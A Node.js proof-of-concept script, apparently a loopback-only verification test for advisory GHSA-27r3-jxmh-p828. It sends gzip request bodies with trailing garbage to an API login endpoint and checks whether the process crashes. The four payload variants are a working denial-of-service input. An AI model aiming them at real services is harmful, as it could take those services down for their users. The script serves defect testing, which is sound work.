// GHSA-27r3-jxmh-p828 against the running API: one anonymous request with a valid gzip
// member followed by trailing bytes. Usage: node gzip-crash.mjs http://127.0.0.1:PORT [path]
import zlib from 'node:zlib';
import http from 'node:http';

const base = new URL(process.argv[2]);
if (base.hostname !== '127.0.0.1') throw new Error('loopback only');
const path = process.argv[3] ?? '/api/v1/auth/login';

const alive = async () => { try { return (await fetch(new URL('/health/live', base), { signal: AbortSignal.timeout(2000) })).status === 200; } catch { return false; } };

const send = (payload, contentType = 'application/json') =>
  new Promise((resolve) => {
    const req = http.request(
      { host: base.hostname, port: base.port, path, method: 'POST', headers: { 'content-type': contentType, 'content-encoding': 'gzip', 'content-length': payload.length } },
      (res) => { let b = ''; res.on('data', (d) => (b += d)); res.on('end', () => resolve({ status: res.statusCode, body: b.slice(0, 200) })); },
    );
    req.on('error', (e) => resolve({ error: e.code ?? e.message }));
    req.setTimeout(5000, () => { req.destroy(); resolve({ error: 'timeout' }); });
    req.end(payload);
  });

const gz = zlib.gzipSync(Buffer.from(JSON.stringify({ email: 'nobody@exemplo.local', password: 'x' })));
const attempts = [
  ['valid member + 4 KiB random trailing', Buffer.concat([gz, Buffer.alloc(4096, 0x41)])],
  ['valid member + gzip magic + garbage', Buffer.concat([gz, Buffer.from([0x1f, 0x8b, 0x08, 0x00]), Buffer.alloc(70000, 0x41)])],
  ['valid member + 200 KiB zeros then garbage', Buffer.concat([gz, Buffer.alloc(200000, 0), Buffer.from('garbage')])],
  ['two members then garbage', Buffer.concat([gz, gz, Buffer.from([0x1f, 0x8b, 0xff, 0xff, 0xff]), Buffer.alloc(100000, 7)])],
];
if (!(await alive())) { console.log('API not alive before the test'); process.exit(2); }
for (const [label, payload] of attempts) {
  const r = await send(payload);
  await new Promise((f) => setTimeout(f, 1500));
  const ok = await alive();
  console.log(JSON.stringify({ label, bytes: payload.length, response: r, apiAliveAfter: ok }));
  if (!ok) { console.log('DEFECT PRESENT: the API process stopped answering after one anonymous request'); process.exit(1); }
}
console.log('API survived all payloads');
process.exit(0);
